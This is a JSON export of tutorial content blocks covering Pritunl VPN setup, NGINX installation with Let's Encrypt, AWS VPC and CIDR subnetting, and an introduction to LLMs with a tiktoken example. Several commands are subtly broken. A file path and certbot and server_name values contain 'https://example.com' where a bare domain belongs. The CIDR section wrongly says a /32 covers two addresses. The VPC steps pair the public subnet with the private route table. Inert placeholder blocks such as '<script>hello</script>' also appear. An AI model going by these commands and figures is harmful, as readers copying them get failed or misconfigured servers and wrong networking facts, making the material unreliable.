    "title": "Step 8: Configure your VPN Server",
    "value": "Create a new organization:\n\n    Navigate to the Organizations tab and create a new organization.\n\nCreate a new user:\n\n    Under the organization, create a new user.\n\nCreate a new VPN server:\n\n    Go to the Servers tab and create a new server.\n    Set it to use the UDP 1194 port (default OpenVPN port).\n\nDownload the VPN profile:\n\n    After creating the server, download the VPN profile for your user.\n    Use this profile with an OpenVPN client to connect to your VPN.",
    "before_description": "Once you log into Pritunl’s web interface, you can configure your VPN server.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-21T19:06:22.992Z"
    },
    "updatedAt": {
      "$date": "2026-01-23T07:20:09.037Z"
    }
  },
  {
    "_id": {
      "$oid": "6933ed78aa91027a57804816"
    },
    "type": "code",
    "asc_index": 0,
    "title": "",
    "value": "<script>hello</script>",
    "before_description": "asdfasdfasdf",
    "after_description": "test",
    "createdAt": {
      "$date": "2025-12-06T08:46:48.060Z"
    },
    "updatedAt": {
      "$date": "2025-12-06T08:46:48.060Z"
    }
  },
  {
    "_id": {
      "$oid": "697321495b8e20d379a8ea4f"
    },
    "type": "code",
    "asc_index": 17,
    "title": "this is the title",
    "value": "ssh -i key admin@svrip ",
    "before_description": "before description",
    "after_description": "after description",
    "createdAt": {
      "$date": "2026-01-23T07:20:41.250Z"
    },
    "updatedAt": {
      "$date": "2026-01-23T07:21:37.033Z"
    }
  },
  {
    "_id": {
      "$oid": "6b16885f618ea085c506771e"
    },
    "type": "text",
    "asc_index": 1,
    "title": "Why is it so fast?",
    "value": "Older web servers create a new thread or process for every single visitor, which eats up memory quickly. NGINX uses an event-driven, asynchronous architecture. A single master process manages lightweight worker processes that can handle thousands of connections simultaneously using minimal RAM.",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-07T10:20:15.726Z"
    },
    "updatedAt": {
      "$date": "2026-12-07T10:20:15.726Z"
    }
  },
  {
    "_id": {
      "$oid": "6b168877618ea085c506771f"
    },
    "type": "text",
    "asc_index": 2,
    "title": "Prerequisites",
    "value": "\n• A Linux server (this guide uses Ubuntu/Debian).\n• A registered domain name (e.g., example.com) with an A record pointing to your server's public IP address. (Required for Let's Encrypt SSL).\n",
    "before_description": "Before you start, make sure you have:",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-07T10:20:39.605Z"
    },
    "updatedAt": {
      "$date": "2026-12-07T10:20:39.605Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1688bb618ea085c5067720"
    },
    "type": "command",
    "asc_index": 3,
    "title": "Step 1: Install NGINX",
    "value": "\nbash\nsudo apt update\nsudo apt install nginx",
    "before_description": "Open your terminal, connect to your server, and install NGINX:",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-07T10:21:47.340Z"
    },
    "updatedAt": {
      "$date": "2026-12-07T10:21:47.340Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1688cc618ea085c5067721"
    },
    "type": "command",
    "asc_index": 4,
    "title": "",
    "value": "bash\nsudo systemctl start nginx\nsudo systemctl enable nginx",
    "before_description": "Once installed, start the service and make sure it runs automatically when your server reboots:",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-07T10:22:04.593Z"
    },
    "updatedAt": {
      "$date": "2026-12-07T10:22:04.593Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1688e8618ea085c5067722"
    },
    "type": "text",
    "asc_index": 5,
    "title": "Verify the Installation",
    "value": "Open your web browser and visit http://your-server-ip or http://example.com. If you see the \"Welcome to nginx!\" landing page, your server is up and running.",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-07T10:22:32.543Z"
    },
    "updatedAt": {
      "$date": "2026-12-07T10:22:32.543Z"
    }
  },
  {
    "_id": {
      "$oid": "6b168902618ea085c5067723"
    },
    "type": "text",
    "asc_index": 6,
    "title": "Step 2: Understand the Configuration File",
    "value": "• /etc/nginx/nginx.conf: The main global configuration file.\n• /etc/nginx/sites-available/: Where you store configuration files for individual websites.\n• /etc/nginx/sites-enabled/: Links to the active site configurations that NGINX actually loads.\nInside these files, you will see two key concepts:\n• Directives: Single-line settings that end with a semicolon (;), such as listen 80;.\n• Contexts (Blocks): Sections wrapped in curly braces {} that group directives together, such as http, server, and location.\n",
    "before_description": "NGINX behavior is controlled by text configuration files located in /etc/nginx/.",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-07T10:22:58.071Z"
    },
    "updatedAt": {
      "$date": "2026-12-07T10:23:26.705Z"
    }
  },
  {
    "_id": {
      "$oid": "6b168955618ea085c5067724"
    },
    "type": "text",
    "asc_index": 7,
    "title": "Step 3: Host a Simple Static Website",
    "value": "Let's configure NGINX to serve a custom HTML page for your domain.",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-07T10:24:21.069Z"
    },
    "updatedAt": {
      "$date": "2026-12-07T10:24:21.069Z"
    }
  },
  {
    "_id": {
      "$oid": "6b16898a618ea085c5067725"
    },
    "type": "command",
    "asc_index": 8,
    "title": "",
    "value": "sudo mkdir -p /var/www/example.com\necho \"<h1>Hello from NGINX!</h1>\" | sudo tee /var/www/https://example.com",
    "before_description": "1. Create a folder for your website and add an index.html file:",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-07T10:25:14.657Z"
    },
    "updatedAt": {
      "$date": "2026-12-07T10:25:14.657Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1689a5618ea085c5067726"
    },
    "type": "command",
    "asc_index": 9,
    "title": "",
    "value": "sudo nano /etc/nginx/sites-available/example.com",
    "before_description": "2. Create a new NGINX configuration file for your domain:",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-07T10:25:41.610Z"
    },
    "updatedAt": {
      "$date": "2026-12-07T10:25:41.610Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1689b6618ea085c5067727"
    },
    "type": "code",
    "asc_index": 10,
    "title": "",
    "value": "server {\n    listen 80;\n    server_name example.com https://example.com;\n\n    root /var/www/example.com;\n    index index.html;\n\n    location / {\n        try_files $uri $uri/ =404;\n    }\n}",
    "before_description": "3. Paste the following configuration (replace example.com with your actual domain):\nnginx",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-07T10:25:58.152Z"
    },
    "updatedAt": {
      "$date": "2026-12-07T10:26:45.178Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1689c5618ea085c5067728"
    },
    "type": "command",
    "asc_index": 11,
    "title": "",
    "value": "sudo ln -s /etc/nginx/sites-available/example.com /etc/nginx/sites-enabled/\nsudo rm /etc/nginx/sites-enabled/default",
    "before_description": "4. Enable your site by linking it to sites-enabled and removing the default welcome site:",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-07T10:26:13.032Z"
    },
    "updatedAt": {
      "$date": "2026-12-07T10:26:13.032Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1690a9618ea085c5067729"
    },
    "type": "code",
    "asc_index": 12,
    "title": " Step 4: Set Up a Reverse Proxy (Optional)",
    "value": "location / {\n        proxy_pass http://127.0.0.1:3000;\n        proxy_set_header Host $host;\n        proxy_set_header X-Real-IP $remote_addr;\n        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;\n        proxy_set_header X-Forwarded-Proto $scheme;\n    }",
    "before_description": "If you are running a backend app—like Node.js, Python, or Go on port 3000—replace the location / block above with this so NGINX forwards traffic to your app:",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-07T10:55:37.907Z"
    },
    "updatedAt": {
      "$date": "2026-12-07T10:55:37.907Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1690ba618ea085c506772a"
    },
    "type": "command",
    "asc_index": 13,
    "title": "Step 5: Test and Reload NGINX",
    "value": "sudo nginx -t",
    "before_description": "Whenever you edit an NGINX configuration file, always test it for syntax errors before reloading. A missing semicolon can stop your entire web server from running.",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-07T10:55:54.721Z"
    },
    "updatedAt": {
      "$date": "2026-12-07T10:55:54.721Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1690ce618ea085c506772b"
    },
    "type": "command",
    "asc_index": 14,
    "title": "",
    "value": "sudo nginx -s reload",
    "before_description": "If you see syntax is ok and test is successful, reload NGINX to apply your changes with zero downtime:",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-07T10:56:14.924Z"
    },
    "updatedAt": {
      "$date": "2026-12-07T10:56:14.924Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1690f1618ea085c506772c"
    },
    "type": "command",
    "asc_index": 15,
    "title": " Step 6: Secure Your Site with Let's Encrypt (Free HTTPS)",
    "value": "sudo apt install certbot python3-certbot-nginx",
    "before_description": "Running a website over plain HTTP is insecure, and modern browsers will mark it as \"Not Secure.\" You can get a free, automated SSL/TLS certificate from Let's Encrypt using a tool called Certbot.\n1. Install Certbot and the NGINX Plugin",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-07T10:56:49.191Z"
    },
    "updatedAt": {
      "$date": "2026-12-07T10:56:49.191Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1690ff618ea085c506772d"
    },
    "type": "command",
    "asc_index": 16,
    "title": "",
    "value": "sudo certbot --nginx -d example.com -d https://example.com",
    "before_description": "\n2. Generate Your SSL Certificate\n\nRun Certbot and pass your domain names:",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-07T10:57:03.128Z"
    },
    "updatedAt": {
      "$date": "2026-12-07T10:57:03.128Z"
    }
  },
  {
    "_id": {
      "$oid": "6b169110618ea085c506772e"
    },
    "type": "text",
    "asc_index": 17,
    "title": "",
    "value": "1. Ask for your email address (for urgent renewal and security notices).\n2. Ask you to agree to the Terms of Service.\n3. Verify that you own the domain.\n4. Automatically edit your NGINX config file to enable HTTPS on port 443 and redirect all HTTP traffic to HTTPS.\n",
    "before_description": "During the setup, Certbot will:",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-07T10:57:20.261Z"
    },
    "updatedAt": {
      "$date": "2026-12-07T10:57:20.261Z"
    }
  },
  {
    "_id": {
      "$oid": "6b169121618ea085c506772f"
    },
    "type": "command",
    "asc_index": 18,
    "title": "",
    "value": "sudo certbot renew --dry-run",
    "before_description": "\n3. Verify Auto-Renewal\n\nLet's Encrypt certificates expire every 90 days, so Certbot automatically sets up a background timer to renew them for you. Test that auto-renewal works properly by running:",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-07T10:57:37.528Z"
    },
    "updatedAt": {
      "$date": "2026-12-07T10:57:37.528Z"
    }
  },
  {
    "_id": {
      "$oid": "6b169134618ea085c5067730"
    },
    "type": "text",
    "asc_index": 19,
    "title": " Common Troubleshooting Tips",
    "value": "• Certbot Fails to Verify Domain: Make sure your domain's DNS A record points to your server's IP address and that ports 80 and 443 are open in your firewall (e.g., sudo ufw allow 'Nginx Full').\n• 403 Forbidden Error: NGINX doesn't have permission to read your website folder, or there is no index.html file inside it.\n• 502 Bad Gateway: Your reverse proxy is working, but your backend app (e.g., on port 3000) isn't running or crashed.\n• Check the Logs: Inspect /var/log/nginx/error.log to see detailed error messages.",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-07T10:57:56.621Z"
    },
    "updatedAt": {
      "$date": "2026-12-07T10:57:56.621Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1ae99726b8b31e2782a671"
    },
    "id": 73,
    "article_id": {
      "$oid": "6b1ae7b026b8b31e2782a668"
    },
    "type": 4,
    "asc_index": 1,
    "title": "Tabel of Content :",
    "value": "<ul>\n    <li>Understanding CIDR Block</li>\n    <li>Calculation the IP address Range by Prefix</li>\n    <li>Create VPC with custom Public/Private Subnet</li>\n</ul>",
    "before_description": "",
    "after_description": "",
    "created_at": "2022-02-23 03:27:27",
    "updated_at": "2022-02-23 03:27:27"
  },
  {
    "_id": {
      "$oid": "6b1ae99726b8b31e2782a672"
    },
    "id": 74,
    "article_id": {
      "$oid": "6b1ae7b026b8b31e2782a668"
    },
    "type": 4,
    "asc_index": 2,
    "title": "Understanding CIDR blocks",
    "value": "CIDR blocks are groups of addresses that share the same prefix and contain the same number of bits. The combination of multiple connecting CIDR blocks into a larger whole, sharing a common network prefix, is what constitutes supernetting.\n<br/>The size of CIDR blocks can be determined by the length of the prefix. ",
    "before_description": "",
    "after_description": "",
    "created_at": "2022-02-23 03:27:27",
    "updated_at": "2022-02-23 03:27:27"
  },
  {
    "_id": {
      "$oid": "6b1ae99726b8b31e2782a673"
    },
    "id": 75,
    "article_id": {
      "$oid": "6b1ae7b026b8b31e2782a668"
    },
    "type": 4,
    "asc_index": 3,
    "title": "Calculation the IP address Range by Prefix",
    "value": "When creating a range, IP addresses are organized sequentially. Thus, the IP address that would follow\n10.0.1.35 would be 10.0.1.36. Once a digit has reached 255, the next IP address in sequential\norder will depend on the previous number. For example, the next address after 10.0.1.255 would be\n10.0.2.0<br/><br/>\n\n2^x is the general form for 2 raised to the power of x. X can be any number from 0 to infinity. 2^x means 2 multiplied by itself x times. For example, 2^3 means 2*2*2 or 8.<br/>\nFor most computer and networking issues, we only need to work with the powers of 2 from 0 to 8.<br/>\n10.0.2.0/32 is the meaning of [ 10.0.2.0 to 10.0.2.0 + 2^(32-32) ] = [ 10.0.2.0 to 10.0.2.1 ] <br/>\n10.0.2.0/24 is the meaning of [ 10.0.2.0 to 10.0.2.0 + 2^(32-24) ] = [ 10.0.2.0 to 10.0.2.255 ] <br/>\n2^(32-prefix) = 2^(32-32) = 2^0 = 1<br/>\n2^(32-prefix) = 2^(32-31) = 2^1 = 2<br/>\n2^(32-prefix) = 2^(32-30) = 2^2 = 4<br/>\n2^(32-prefix) = 2^(32-29) = 2^3 = 8<br/>\n2^(32-prefix) = 2^(32-28) = 2^4 = 16<br/>\n2^(32-prefix) = 2^(32-27) = 2^5 = 32<br/>\n2^(32-prefix) = 2^(32-26) = 2^6 = 64<br/>\n2^(32-prefix) = 2^(32-25) = 2^7 = 128<br/>\n2^(32-prefix) = 2^(32-24) = 2^8 = 256<br/>\netc...",
    "before_description": "Calculation the IP address Range (also called a prefix). ",
    "after_description": "",
    "created_at": "2022-02-23 03:27:27",
    "updated_at": "2022-02-23 03:27:27",
    "deleted_at": ""
  },
  {
    "_id": {
      "$oid": "6b1ae99726b8b31e2782a674"
    },
    "id": 76,
    "article_id": {
      "$oid": "6b1ae7b026b8b31e2782a668"
    },
    "type": 1,
    "asc_index": 4,
    "title": "Create VPC with custom Public/Private Subnet",
    "value": "media/articles/how-to-create-vpc-with-public-private-subnets/sample-vpc-with-subnets.png",
    "before_description": "Let's create VPC as the following diagram.",
    "after_description": "IP range of the subnet can not be increase than the CIDR block range. I deleted default vpc. so let's create new one as our need.",
    "created_at": "2022-02-23 03:27:27",
    "updated_at": "2022-02-23 03:27:27",
    "deleted_at": ""
  },
  {
    "_id": {
      "$oid": "6b1ae99726b8b31e2782a675"
    },
    "id": 77,
    "article_id": {
      "$oid": "6b1ae7b026b8b31e2782a668"
    },
    "type": 1,
    "asc_index": 5,
    "title": "Let's go to VPC console and Create.new one. ",
    "value": "media/articles/how-to-create-vpc-with-public-private-subnets/click-vpc.png",
    "before_description": "",
    "after_description": "",
    "created_at": "2022-02-23 03:27:27",
    "updated_at": "2022-02-23 03:27:27",
    "deleted_at": ""
  },
  {
    "_id": {
      "$oid": "6b1ae99726b8b31e2782a676"
    },
    "id": 78,
    "article_id": {
      "$oid": "6b1ae7b026b8b31e2782a668"
    },
    "type": 1,
    "asc_index": 6,
    "title": "",
    "value": "media/articles/how-to-create-vpc-with-public-private-subnets/lunchvpc.png",
    "before_description": "Click on Lunch VPC Wizard",
    "after_description": "",
    "created_at": "2022-02-23 03:27:27",
    "updated_at": "2022-02-23 03:27:27",
    "deleted_at": ""
  },
  {
    "_id": {
      "$oid": "6b1ae99726b8b31e2782a677"
    },
    "id": 79,
    "article_id": {
      "$oid": "6b1ae7b026b8b31e2782a668"
    },
    "type": 1,
    "asc_index": 7,
    "title": "",
    "value": "media/articles/how-to-create-vpc-with-public-private-subnets/selectPubic.png",
    "before_description": "select \"VPC with a Single Public Subnet\" then click on \"Select\".",
    "after_description": "after that , we will create another CIDR Block and public / private subnets.",
    "created_at": "2022-02-23 03:27:27",
    "updated_at": "2022-02-23 03:27:27",
    "deleted_at": ""
  },
  {
    "_id": {
      "$oid": "6b1ae99726b8b31e2782a678"
    },
    "id": 80,
    "article_id": {
      "$oid": "6b1ae7b026b8b31e2782a668"
    },
    "type": 1,
    "asc_index": 8,
    "title": "Create vpc with 1 CIDR block and 1 public subnet.",
    "value": "media/articles/how-to-create-vpc-with-public-private-subnets/vpcwithpublic.png",
    "before_description": "let create one CIDR Block range : 10.0.0.0/16 and  one public subnet range 10.0.1.0/24. with this subnet we will get ip from 10.0.1.0 to 10.0.1.255. name is \" Demo - Public subnet \"",
    "after_description": "for the next, let's study why \"Demo - Public subnet\" become \"public\". why? ",
    "created_at": "2022-02-23 03:27:27",
    "updated_at": "2022-02-23 03:27:27",
    "deleted_at": ""
  },
  {
    "_id": {
      "$oid": "6b1ae99726b8b31e2782a679"
    },
    "id": 81,
    "article_id": {
      "$oid": "6b1ae7b026b8b31e2782a668"
    },
    "type": 1,
    "asc_index": 9,
    "title": "",
    "value": "media/articles/how-to-create-vpc-with-public-private-subnets/demo-public-routetable.png",
    "before_description": "Why \"Demo - PUblic subnet\" become Public subnet? anser is  because of \"Internet gateway\". our demo publci subnet is associated with internet gateway as 0.0.0.0/0 IGW. keep in mind, direct internet gateway means public subnet.",
    "after_description": "Within the public subnet, we can create public instances. public instance mean \" can be accessed over the  internet even out of aws cloud\".",
    "created_at": "2022-02-23 03:27:27",
    "updated_at": "2022-02-23 03:27:27",
    "deleted_at": ""
  },
  {
    "_id": {
      "$oid": "6b1ae99726b8b31e2782a67a"
    },
    "id": 82,
    "article_id": {
      "$oid": "6b1ae7b026b8b31e2782a668"
    },
    "type": 1,
    "asc_index": 10,
    "title": "Create Private Subnet",
    "value": "media/articles/how-to-create-vpc-with-public-private-subnets/create-private-subnet.png",
    "before_description": "for now , let's create private subnet. name as \"Demo-Private_subnet\".",
    "after_description": "After we create subnet. we have to configure route table for our \"demo-private-subnet\".",
    "created_at": "2022-02-23 03:27:27",
    "updated_at": "2022-02-23 03:27:27",
    "deleted_at": ""
  },
  {
    "_id": {
      "$oid": "6b1ae99726b8b31e2782a67b"
    },
    "id": 83,
    "article_id": {
      "$oid": "6b1ae7b026b8b31e2782a668"
    },
    "type": 1,
    "asc_index": 11,
    "title": "Create NAT Gateway",
    "value": "media/articles/how-to-create-vpc-with-public-private-subnets/clicknatgateway.png",
    "before_description": "If we do not configure anything, resource from our private subnet will not get internet access. to get the internet access, we have to create NAT gateway first and setup route table for our subnet.",
    "after_description": "",
    "created_at": "2022-02-23 03:27:27",
    "updated_at": "2022-02-23 03:27:27",
    "deleted_at": ""
  },
  {
    "_id": {
      "$oid": "6b1ae99726b8b31e2782a67c"
    },
    "id": 84,
    "article_id": {
      "$oid": "6b1ae7b026b8b31e2782a668"
    },
    "type": 1,
    "asc_index": 12,
    "title": "",
    "value": "media/articles/how-to-create-vpc-with-public-private-subnets/create-Nat.png",
    "before_description": "Your Nat gateway must be within Public Subnet and must has Public IP, Generate Elastic IP too.",
    "after_description": "and then click on \"create nat gateway\".",
    "created_at": "2022-02-23 03:27:27",
    "updated_at": "2022-02-23 03:27:27",
    "deleted_at": ""
  },
  {
    "_id": {
      "$oid": "6b1ae99726b8b31e2782a67d"
    },
    "id": 85,
    "article_id": {
      "$oid": "6b1ae7b026b8b31e2782a668"
    },
    "type": 1,
    "asc_index": 13,
    "title": "Create and Configure Private Route Table",
    "value": "https://d2y7r2fmr1u4v.cloudfront.net/article/how-to-create-vpc-with-public-private-subnet/clickonrt.png",
    "before_description": "Choose from navigation.",
    "after_description": "",
    "created_at": "2022-02-23 03:27:27",
    "updated_at": "2022-02-23 03:27:27",
    "deleted_at": ""
  },
  {
    "_id": {
      "$oid": "6b1ae99726b8b31e2782a67e"
    },
    "id": 86,
    "article_id": {
      "$oid": "6b1ae7b026b8b31e2782a668"
    },
    "type": 1,
    "asc_index": 14,
    "title": "",
    "value": "https://d2y7r2fmr1u4v.cloudfront.net/article/how-to-create-vpc-with-public-private-subnet/create-rt.png",
    "before_description": "just follow as the following image.",
    "after_description": "",
    "created_at": "2022-02-23 03:27:27",
    "updated_at": "2022-02-23 03:27:27",
    "deleted_at": ""
  },
  {
    "_id": {
      "$oid": "6b1ae99726b8b31e2782a67f"
    },
    "id": 87,
    "article_id": {
      "$oid": "6b1ae7b026b8b31e2782a668"
    },
    "type": 1,
    "asc_index": 15,
    "title": "Edit routes",
    "value": "https://d2y7r2fmr1u4v.cloudfront.net/article/how-to-create-vpc-with-public-private-subnet/edit-routetable.png",
    "before_description": "It is time to map our NAT Gateway to our private route table. first we have to edit routes on our route table.",
    "after_description": "",
    "created_at": "2022-02-23 03:27:27",
    "updated_at": "2022-02-23 03:27:27",
    "deleted_at": ""
  },
  {
    "_id": {
      "$oid": "6b1ae99726b8b31e2782a680"
    },
    "id": 88,
    "article_id": {
      "$oid": "6b1ae7b026b8b31e2782a668"
    },
    "type": 1,
    "asc_index": 16,
    "title": "Add route",
    "value": "https://d2y7r2fmr1u4v.cloudfront.net/article/how-to-create-vpc-with-public-private-subnet/1.png",
    "before_description": "click on \"Add Route\"",
    "after_description": "",
    "created_at": "2022-02-23 03:27:27",
    "updated_at": "2022-02-23 03:27:27",
    "deleted_at": ""
  },
  {
    "_id": {
      "$oid": "6b1ae99726b8b31e2782a681"
    },
    "id": 89,
    "article_id": {
      "$oid": "6b1ae7b026b8b31e2782a668"
    },
    "type": 1,
    "asc_index": 17,
    "title": "Choose NAT gateway",
    "value": "https://d2y7r2fmr1u4v.cloudfront.net/article/how-to-create-vpc-with-public-private-subnet/2.png",
    "before_description": "destination must be 0.0.0.0/0 and choose NAT Gateway.",
    "after_description": "",
    "created_at": "2022-02-23 03:27:27",
    "updated_at": "2022-02-23 03:27:27",
    "deleted_at": ""
  },
  {
    "_id": {
      "$oid": "6b1ae99726b8b31e2782a682"
    },
    "id": 90,
    "article_id": {
      "$oid": "6b1ae7b026b8b31e2782a668"
    },
    "type": 1,
    "asc_index": 18,
    "title": "Save Change",
    "value": "https://d2y7r2fmr1u4v.cloudfront.net/article/how-to-create-vpc-with-public-private-subnet/3.png",
    "before_description": "choose your NAT Gateway and press on \"Save Change\".",
    "after_description": "after adding NAT route to our route table, we have to associate our private route table and our private subnet.",
    "created_at": "2022-02-23 03:27:27",
    "updated_at": "2022-02-23 03:27:27",
    "deleted_at": ""
  },
  {
    "_id": {
      "$oid": "6b1ae99726b8b31e2782a683"
    },
    "id": 91,
    "article_id": {
      "$oid": "6b1ae7b026b8b31e2782a668"
    },
    "type": 1,
    "asc_index": 19,
    "title": "Subnet Associations",
    "value": "https://d2y7r2fmr1u4v.cloudfront.net/article/how-to-create-vpc-with-public-private-subnet/4.png",
    "before_description": "",
    "after_description": "",
    "created_at": "2022-02-23 03:27:27",
    "updated_at": "2022-02-23 03:27:27",
    "deleted_at": ""
  },
  {
    "_id": {
      "$oid": "6b1ae99726b8b31e2782a684"
    },
    "id": 92,
    "article_id": {
      "$oid": "6b1ae7b026b8b31e2782a668"
    },
    "type": 1,
    "asc_index": 20,
    "title": "Save Association",
    "value": "https://d2y7r2fmr1u4v.cloudfront.net/article/how-to-create-vpc-with-public-private-subnet/5.png",
    "before_description": "choose your public subnet and then click on \"save association\"",
    "after_description": "after all, we have 2 subnets, public and private.",
    "created_at": "2022-02-23 03:27:27",
    "updated_at": "2022-02-23 03:27:27",
    "deleted_at": ""
  },
  {
    "_id": {
      "$oid": "6b1ae99726b8b31e2782a685"
    },
    "id": 93,
    "article_id": {
      "$oid": "6b1ae7b026b8b31e2782a668"
    },
    "type": 4,
    "asc_index": 21,
    "title": "Conclusion:",
    "value": "",
    "before_description": "create VPC with one CIDR block. then Create Public Subnet With Internet Gateway, then Create NAT Gateway to pass Internet access from Internet Gateway to Private Subnet.",
    "after_description": "Thank for reading my article.",
    "created_at": "2022-02-23 03:27:27",
    "updated_at": "2022-02-23 03:27:27",
    "deleted_at": ""
  },
  {
    "_id": {
      "$oid": "6b1c39b899d993876b4148c5"
    },
    "type": "text",
    "asc_index": 0,
    "title": "1. Understanding LLM",
    "value": "\nExamples include:\n\nChatGPT\nOpenAI's conversational AI product.\n\nClaude\nAnthropic's AI assistant.\n\nGemini\nGoogle's AI model family and assistant.\n\nLlama\nMeta's family of language models.",
    "before_description": "LLM stands for Large Language Model.\n\nIt is an AI model trained on large amounts of text and other data to understand and generate human-like language.",
    "after_description": null,
    "createdAt": {
      "$date": "2026-12-11T17:58:16.478Z"
    },
    "updatedAt": {
      "$date": "2026-12-12T15:12:09.386Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1c39c999d993876b4148c6"
    },
    "type": "image",
    "asc_index": 1,
    "title": "2. How does an LLM work?",
    "value": "1797088450560-Screenshot-2026-12-12-at-21.43.53.png",
    "before_description": "Let's use a simple example.\n\nImagine you send this prompt:\nWhat is the capital city of Japan?\n\nAn LLM processes your input and predicts the next token based on patterns learned during training.\n\nConceptually:",
    "after_description": "The important concept is that an LLM does not simply search a database for the answer. It generates a response based on learned patterns and the information available in its context.\n\nThis is why LLMs can sometimes produce incorrect information, even when the response sounds convincing. This is commonly called a hallucination.",
    "createdAt": {
      "$date": "2026-12-11T17:58:33.961Z"
    },
    "updatedAt": {
      "$date": "2026-12-12T15:14:37.454Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1c39de99d993876b4148c7"
    },
    "type": "text",
    "asc_index": 2,
    "title": "3. Important LLM terminology",
    "value": "Term:Meaning\nToken:\tA unit of text processed by a model\nContext window:\tMaximum amount of context a model can process\nInference:\tUsing a trained model to generate output\nTraining:\tTeaching a model patterns using data\nEmbedding:\tNumerical representation of information\nTemperature:\tControls randomness in generation\nHallucination:\tGenerated information that is incorrect or unsupported\nFine-tuning:\tFurther training a model for a particular purpose",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-11T17:58:54.294Z"
    },
    "updatedAt": {
      "$date": "2026-12-12T15:18:18.184Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1d660308f3f569179ddda6"
    },
    "type": "image",
    "asc_index": 3,
    "title": "4. How does this fit into your Node.js architecture?",
    "value": "1797088748443-Screenshot-2026-12-12-at-21.43.05.png",
    "before_description": "As a software engineer, we probably already understand API integration.\n\nAn LLM can be integrated into an application just like another external service.",
    "after_description": "For example, you could build:\n- AI customer support applications.\n- Intelligent document processing.\n- AI-powered search engines.\n- Automated code review systems.\n- AI agents that interact with external APIs.\nThis is where your existing backend, database, cloud, and distributed-system knowledge becomes valuable.",
    "createdAt": {
      "$date": "2026-12-12T15:19:31.302Z"
    },
    "updatedAt": {
      "$date": "2026-12-12T15:19:31.302Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1d688a08f3f569179ddda7"
    },
    "type": "text",
    "asc_index": 4,
    "title": "Tokens, Tokenisation, Context Windows & Transformer Architecture",
    "value": "we'll go deeper into how that actually works.\n\nSince we have a strong software engineering background, I'll explain these concepts using programming examples and system architecture.",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-12T15:30:18.673Z"
    },
    "updatedAt": {
      "$date": "2026-12-12T15:30:18.673Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1d691e08f3f569179ddda8"
    },
    "type": "image",
    "asc_index": 5,
    "title": "5 What is a Token?",
    "value": "1797089564664-Screenshot-2026-12-12-at-22.01.31.png",
    "before_description": "A token is a unit of text that an LLM processes.\n\nA token is not necessarily a complete word. It can be:\n- A complete word.\n- Part of a word.\n- Punctuation.\n- A number or symbol.\n- A combination of characters.\nFor example, consider this sentence:\nI love programming with TypeScript.\n\nA tokenizer might split it into tokens similar to:",
    "after_description": "Illustrative token split only. Actual tokenisation depends on the model and tokenizer.\nNotice that TypeScript could be split into multiple tokens.\n\nImportant: One token does not equal one word.\n\nFor English text, a rough estimation is:\n- 1 token ≈ 0.75 words.\n- 100 tokens ≈ 75 words.\n- 1,000 tokens ≈ 750 words.\nThese are estimates, not fixed conversions.",
    "createdAt": {
      "$date": "2026-12-12T15:32:46.778Z"
    },
    "updatedAt": {
      "$date": "2026-12-12T15:32:46.778Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1d697b08f3f569179ddda9"
    },
    "type": "image",
    "asc_index": 6,
    "title": "What is Tokenisation?",
    "value": "1797089635792-Screenshot-2026-12-12-at-22.03.38.png",
    "before_description": "Tokenisation is the process of converting text into tokens that the model can process.\n\nLet's look at the processing pipeline.",
    "after_description": "Why convert text into numbers?\n\nBecause neural networks operate on numerical data, not directly on human-readable text.",
    "createdAt": {
      "$date": "2026-12-12T15:34:19.557Z"
    },
    "updatedAt": {
      "$date": "2026-12-12T15:34:19.557Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1d698d08f3f569179dddaa"
    },
    "type": "command",
    "asc_index": 7,
    "title": "Practical example: Node.js",
    "value": "npm install tiktoken",
    "before_description": "You can experiment with tokenisation using the tiktoken library.",
    "after_description": "",
    "createdAt": {
      "$date": "2026-12-12T15:34:37.202Z"
    },
    "updatedAt": {
      "$date": "2026-12-12T15:34:37.202Z"
    }
  },
  {
    "_id": {
      "$oid": "6b1d699a08f3f569179dddab"
    },
    "type": "code",
    "asc_index": 8,
    "title": "",
    "value": "import { get_encoding } from \"tiktoken\";\n\nconst encoder = get_encoding(\"cl100k_base\");\n\nconst message = \"Hello, how are you?\";\n\nconst tokens = encoder.encode(message);\n\nconsole.log(\"Token IDs:\", tokens);\nconsole.log(\"Token count:\", tokens.length);\n\nencoder.free();",
    "before_description": "Typescript code:",
